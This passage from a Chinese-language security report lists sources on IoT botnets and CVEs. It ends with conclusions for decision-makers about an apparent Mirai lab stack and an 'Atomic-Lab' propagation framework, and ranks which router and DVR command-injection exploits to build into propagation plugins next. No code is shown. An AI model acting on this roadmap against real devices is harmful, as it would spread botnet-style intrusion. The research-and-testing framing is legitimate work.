| S6 | Fortinet FortiGuard Labs, “A Wicked Family of Bots”, 2018-05-17. https://www.fortinet.com/blog/threat-research/a-wicked-family-of-bots |
| S7 | Fortinet FortiGuard Labs (Vincent Li), “Tracking Mirai Variant Nexcorium: A Vulnerability-Driven IoT Botnet Campaign”, 2026-04-17. https://www.fortinet.com/blog/threat-research/tracking-mirai-variant-nexcorium-a-vulnerability-driven-iot-botnet-campaign |
| S8 | IBM X-Force Exchange, “A New Botnet Named Mozi”. https://exchange.xforce.ibmcloud.com/collection/A-New-Botnet-Named-Mozi-772200ba9c0b772678384a187743f359 |
| S9 | Radware, “The Rise of Botnets” (IoT threat report; Hajime 61 default passwords + 5up + ARRIS; SYN scan 23/5358). https://www.radware.com/getattachment/Security/IoT-Insights/2110/Radware_Rise_of_Botnets.pdf.aspx/?lang=en-US |
| S10 | Radware ERT, “BrickerBot — Discovery and Analysis of a PDoS Tool”. https://www.radware.com/getattachment/Security/Threat-Advisories-and-Attack-Reports/1418/ERT-Alert-BrickerBot-PDoS-2.pdf.aspx/?lang=en-US |
| S11 | NSF PAR / USENIX, “Measurement and Analysis of Hajime, a Peer-to-peer IoT Botnet”. https://par.nsf.gov/biblio/10096257/media/xml |
| S12 | AhnLab ASEC, “Linux SSH サーバーを対象として拡散している Tsunami DDoS マルウェア”. https://asec.ahnlab.com/jp/54424/ |
| S13 | ACM Digital Library, “The Tangled Genealogy of IoT Malware” (Tsunami m68k/SuperH, Gafgyt lineage). https://dlnext.acm.org/doi/fullHtml/10.1145/3427228.3427256 |
| S14 | TWCERT/CC, “一種針對ARC處理器攻擊的殭屍網路病毒Mirai Okiru”. https://www.twcert.org.tw/newepaper/cp-65-732-11a8f-3.html |
| S15 | NIST NVD, CVE-2017-17215. https://nvd.nist.gov/vuln/detail/CVE-2017-17215 |
| S16 | SANS Internet Storm Center / DShield, “When Cameras and Routers attack Phones. Spike in CVE-2014-8361 Exploits Against Port 52869”. https://www.dshield.org/diary/When+Cameras+and+Routers+attack+Phones.+Spike+in+CVE-2014-8361+Exploits+Against+Port+52869/23942 |
| S17 | Cujo, “The 2022-2023 IoT Botnet Report – Vulnerabilities Targeted: It’s All About Command Injection” (GPON 10561/10562 request details). https://cujo.com/blog/the-2022-2023-iot-botnet-report-vulnerabilities-targeted/ |
| S18 | Vulnerability-Lookup (CIRCL), CVE-2016-20016 (MVPower / JAWS `/shell`). https://vulnerability.circl.lu/vuln/cve-2016-20016 |
| S19 | Vulnerability-Lookup (CIRCL), CVE-2016-20017 (D-Link DSL-2750B). https://vulnerability.circl.lu/vuln/cve-2016-20017 |
| S20 | Vulnerability-Lookup (CIRCL), CVE-2016-15047 (AVTECH CloudSetup.cgi). https://vulnerability.circl.lu/vuln/cve-2016-15047 |
| S21 | Vulnerability-Lookup (CIRCL), CVE-2018-25118 (GeoVision `/PictureCatch.cgi`). https://vulnerability.circl.lu/vuln/cve-2018-25118 |
| S22 | CVE.org, CVE-2025-34129 (LILIN DVR; Moobot in the wild). https://www.cve.org/CVERecord?id=CVE-2025-34129 |
| S23 | Fidus Information Security, “Remote Code Execution in Tenda AC15 (CVE-2018-5767)”. https://www.fidusinfosec.com/remote-code-execution-cve-2018-5767 |
| S24 | NIST NVD, CVE-2018-5767. https://nvd.nist.gov/vuln/detail/CVE-2018-5767 |
| S25 | CISA, Known Exploited Vulnerabilities Catalog (CVE-2016-6277 2022-03-07; CVE-2016-20017 2024-01-08; CVE-2014-8361 2023-09-18; CVE-2021-36260 2022-01-10; CVE-2019-1653 2021-11-03; CVE-2015-2051 2022-02-10; CVE-2025-29635 2026-04-24 等). https://www.cisa.gov/known-exploited-vulnerabilities-catalog |
| S26 | Vulnerability-Lookup (CIRCL), CVE-2024-12847 (Netgear DGN1000 setup.cgi; in-the-wild since 2017). https://vulnerability.circl.lu/vuln/cve-2024-12847 |
| S27 | Vulnerability-Lookup (CIRCL), CVE-2025-34037 (Linksys E-series tmUnblock/hndUnblock :8080). https://vulnerability.circl.lu/vuln/CVE-2025-34037 |
| S28 | CVE.org / NVD, CVE-2025-34043 (Vacron NVR board.cgi); VulnCheck 2026 Exploit Intelligence Report (IoT Reaper/Mirai/RondoDox association). https://www.cve.org/CVERecord?id=CVE-2025-34043 ; https://www.vulncheck.com/hubfs/Research/2026-VulnCheck-Exploit-Intelligence-Report.pdf |
| S29 | CVE.org, CVE-2025-34036 (TVT white-label CCTV-DVR / Cross Web Server :81/:82; `language` tar injection). https://www.cve.org/CVERecord?id=CVE-2025-34036 |
| S30 | Fortinet FortiGuard Labs, “Botnets Continue Exploiting CVE-2023-1389 for Wide-Scale Spread”, 2024-04-16. https://www.fortinet.com/blog/threat-research/botnets-continue-exploiting-cve-2023-1389-for-wide-scale-spread |
| S31 | Palo Alto Networks Unit 42, “A Deep Dive Into Attempted Exploitation of CVE-2023-33538”, 2026-04-16. https://unit42.paloaltonetworks.com/exploitation-of-cve-2023-33538/ |
| S32 | Fortinet FortiGuard Labs, “RondoDox Unveiled: Breaking Down a New Botnet Threat”, 2025-07-03. https://www.fortinet.com/blog/threat-research/rondobox-unveiled-breaking-down-a-botnet-threat |
| S33 | Fortinet FortiGuard Labs, “The Resurgence of IoT Malware: Inside the Mirai-Based Botnet Campaign” (Gayfemboy), 2025-08-22. https://www.fortinet.com/blog/threat-research/iot-malware-gayfemboy-mirai-based-botnet-campaign |
| S34 | Fortinet FortiGuard Labs, “Mirai-based Botnet – Moobot Targets Hikvision Vulnerability”. https://www.fortinet.com/blog/threat-research/mirai-based-botnet-moobot-targets-hikvision-vulnerability |
| S35 | NIST NVD, CVE-2019-1653 / CVE-2019-1652 (Cisco RV320/RV325). https://nvd.nist.gov/vuln/detail/CVE-2019-1653 ; https://nvd.nist.gov/vuln/detail/CVE-2019-1652 |
| S36 | NIST NVD, CVE-2017-18368 (Zyxel P660HN-T1A ViewLog.asp) / CVE-2017-6884 (authenticated diagnostic injection). https://nvd.nist.gov/vuln/detail/CVE-2017-18368 ; https://nvd.nist.gov/vuln/detail/CVE-2017-6884 |
| S37 | Tenable, “Zyxel Router Command Injection Vulnerability (CVE-2017-6884)”. https://www.tenable.com/plugins/nessus/185418 |
| S38 | NIST NVD, CVE-2021-36260 (Hikvision web server command injection) / CVE-2021-33044 / CVE-2021-33045 (Dahua auth bypass). https://nvd.nist.gov/vuln/detail/CVE-2021-36260 ; https://nvd.nist.gov/vuln/detail/CVE-2021-33044 ; https://nvd.nist.gov/vuln/detail/CVE-2021-33045 |
| S39 | NIST NVD, CVE-2024-12856 (Four-Faith) / CVE-2024-7120 (Raisecom). https://nvd.nist.gov/vuln/detail/CVE-2024-12856 ; https://nvd.nist.gov/vuln/detail/CVE-2024-7120 |
| S40 | NIST NVD, CVE-2025-29635 (D-Link DIR-823X) and Akamai 2026-04 Mirai campaign analysis. https://nvd.nist.gov/vuln/detail/CVE-2025-29635 ; https://www.akamai.com/blog/security-research/2026/apr/cve-2025-29635-mirai-campaign-targets-d-link-devices |
| S41 | NIST NVD, CVE-2024-3721 (TBK DVR) and public PoC `netsecfish/tbk_dvr_command_injection`. https://nvd.nist.gov/vuln/detail/CVE-2024-3721 ; https://github.com/netsecfish/tbk_dvr_command_injection |
| S42 | NIST NVD, CVE-2024-3721 detail (CNA 6.3, PR:L) / CVE-2016-10372 (Eir D1000) / CVE-2015-2051 (D-Link DIR-645). https://nvd.nist.gov/vuln/detail/CVE-2024-3721 ; https://nvd.nist.gov/vuln/detail/CVE-2016-10372 ; https://nvd.nist.gov/vuln/detail/CVE-2015-2051 |
| S43 | CERT-FR, “Campagne d'attaque contre des routeurs DSL” (CERTFR-2016-ALE-009). https://cert.cyber.gouv.fr/alerte/CERTFR-2016-ALE-009/ |
| S44 | Fortinet FortiGuard Labs, “Botnets Continue to Target Aging D-Link Vulnerabilities”, 2024-12-26. https://www.fortinet.com/blog/threat-research/botnets-continue-to-target-aging-d-link-vulnerabilities |
| S45 | Exploit-DB entries cited: EDB-24475 (Linksys E1500/E2500 multiple), EDB-41471 (MVPower DVR / JAWS `/shell`), EDB-41598 (Netgear R7000/R6400), EDB-43055 (Netgear DGN1000 setup.cgi), EDB-43414 (Huawei HG532), EDB-43982 (GeoVision), EDB-44576 (GPON), EDB-44760 (D-Link DSL-2750B), EDB-40500 (AVTECH), EDB-37169 (Realtek miniigd), EDB-40740 (Eir D1000). https://www.exploit-db.com/exploits/24475 ; …（各编号可按 `https://www.exploit-db.com/exploits/<EDB>` 访问） |
| S46 | Trend Micro, “New Linux Malware Exploits CGI Vulnerability” (AVTECH CloudSetup.cgi) and “Source Code of IoT Botnet Satori Publicly Released on Pastebin”. https://www.trendmicro.com/en_us/research/17/c/new-linux-malware-exploits-cgi-vulnerability.html ; https://www.trendmicro.com/vinfo/us/security/news/internet-of-things/source-code-of-iot-botnet-satori-publicly-released-on-pastebin |
| S47 | Palo Alto Networks Unit 42, “New Mirai Variant Targets Enterprise Wireless Presentation and Display Systems” (Zyxel P660HN RCE / ViewLog.asp). https://origin-unit42.paloaltonetworks.com/ja/new-mirai-variant-targets-enterprise-wireless-presentation-display-systems/ |

---

## 8. 最终结论（给决策者的三句话）

1. **Mirai 实验栈已完整补齐并可做静态研究**（97/97、0 缺失），但它只是“Telnet 默认口令 + loader/DLR”的参考实现；没有 CVE exploit，且不应直接并入运行中的 Atomic C2。本机无 Zig，C 组件只能等装 Zig/用上游预编译；Go 的 CNC/scanListen 可用本地 Go 单独构建。
2. **Atomic-Lab 的传播框架比 Mirai 实验栈更工程化**（插件/Executor/签名制品投递/Scope/审计），但 IoT 利用面几乎空白：仅两个 check-only 候选插件，默认凭据虽有 68 条却只喂 SSH/Telnet 42 条且不按协议过滤，退避/锁定默认全关。
3. **下一步最划算的投入是 P0 的 HTTP/SOAP 命令注入插件化**：先建通用基元与 mock 测试，再做 HG532、Realtek miniigd、GPON、D-Link DSL-2750B、MVPower/JAWS，并把 TBK DVR 从候选探测升级为受控利用/投递；认证后利用（DIR-823X、AVTECH、LILIN、Four-Faith 等）放 P1，内存破坏/P2P/持久化放 P2。
